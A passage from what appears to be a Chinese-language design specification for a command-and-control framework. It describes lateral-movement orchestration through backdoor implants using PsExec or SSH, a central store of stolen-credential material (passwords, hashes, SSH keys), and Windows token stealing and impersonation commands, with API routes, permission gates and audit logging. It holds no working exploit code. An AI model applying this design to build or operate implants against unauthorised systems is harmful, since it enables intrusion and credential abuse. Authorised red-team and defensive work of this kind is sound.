**master 编排**：`POST /api/v1/c2/lateral/exec`（`host:danger`）同步预检后即回
「已受理」，后台管线轮询 0xB8 结果，成功且 `auto_start`（缺省真）自动下发 0xB6；
失败/超时写审计终态、链路留 pending。审计动作 `lateral_exec`。父级能力门控：
`caps` 含 `lateral_exec_psexec_v1` / `lateral_exec_ssh_v1` 才可下发对应技术；
旧后门回报「不支持该功能」并继续心跳。

### 10.2 平台级凭据本（cred_store_v1）

凭据本是**平台级凭据资产层**，持有方唯一化为**文件节点**：一条凭据 = `cred` 桶里的
一个密文对象（对象 key 即凭据 id）+ 一行 `file_cred` 元数据（表内无任何明文或
密文列）。加密密钥由文件节点本地秘密 `keys.cred_secret` 经域分离派生（信息域
`xt-cred/v1/store-key`），**绝不轮换**、且不与接入密钥绑定（`--regen-key` 不影响
凭据本）；轮换或清空该秘密会使全部凭据不可解密。

`FileWorkerService` 新增四个可选方法（独立可选接口
`fileworker.CredentialStore`）：

| 方法 | 语义 |
|---|---|
| `PutCredential` | 新增/替换（id 空=新建）；kind 取 `pw`/`hash`/`sshkey`；应答只回 id，不回显明文 |
| `ListCredentials` | 仅元数据（id/username/kind/remark/created_by/created_at/last_used_at/use_count） |
| `GetCredential` | 返回明文，供 master 编排 0xB8 与控制台按需回显（`/c2/cred/get`）；节点侧审计每次读取并累计 use |
| `DelCredential` | 幂等删除（记录与对象一并删） |

**桶权限**：`cred` 分区对一切数据面凭证关闭——`GrantTransfer` 与
`GrantOperatorAccess` 遇 `bucket=cred` 一律拒绝签发（任何角色、任何方向）；
被控端数据面不存在能命中 `cred` 桶对象的路径。凭据的唯一读写路径是上述四个
控制面方法。

明文经 master→节点 gRPC 的边界与 `relay_key` 相同（`GetLateralTask`）：管理网络
必须受信。master 路由 `/c2/cred/{list,put,del}`（list=`host:view`，
put/del=`host:danger`），请求体携带目标文件节点；审计 `cred_put`/`cred_del`
（只记 id/用户名/节点名/操作人）。0xB8 的凭据引用向**所选文件节点**解析——
凭据不再绑定监听器，任何监听器的父级都能引用同一条凭据。旧文件节点回
`UNIMPLEMENTED`，master 提示「文件节点未升级」且不写离线原因；节点自述特征
`cred_store_v1`（`meta_json.features`），master 据此 fail-closed 判定能否编排。

**监听器侧凭据本已下线**：`ListenerWorkerService` 的四个 lateral-cred 方法、
`listenerworker.LateralCredentialProvider` 与特征 `lateral_cred_v1` 整体移除；
存量监听器凭据本条目需人工重录进文件节点凭据本（master 拿不到监听器密文，
无自动迁移路径）。

### 10.3 令牌操纵（0xB9）

`0xB9`（`TOKEN`）内容为子动作：`steal|<pid>`、`make|<b64(user)>|<b64(pass)>|`
`<logontype>`、`revert`、`status`。仅 Windows 后门（caps 含 `token_ops_v1`）；
Linux 后门回报「不支持该功能」。Windows 模拟是线程级语义：后门以一条
`runtime.LockOSThread` 的专用令牌线程承载模拟，`make`/`revert` 与 0xB8 `token:`
形态的 SMB/SCM 序列都在该线程执行；单一活跃模拟槽（steal/make 替换前一个）。
`make` 缺省登录类型为「仅网络凭据」（runas /netonly 语义）。master 路由
`POST /c2/token/{steal,make,revert,status}`（`host:op`），审计 `token_steal`/
`token_make`/`token_revert`（记 PID/用户名，绝不记口令）；口令段落库/展示掩码。
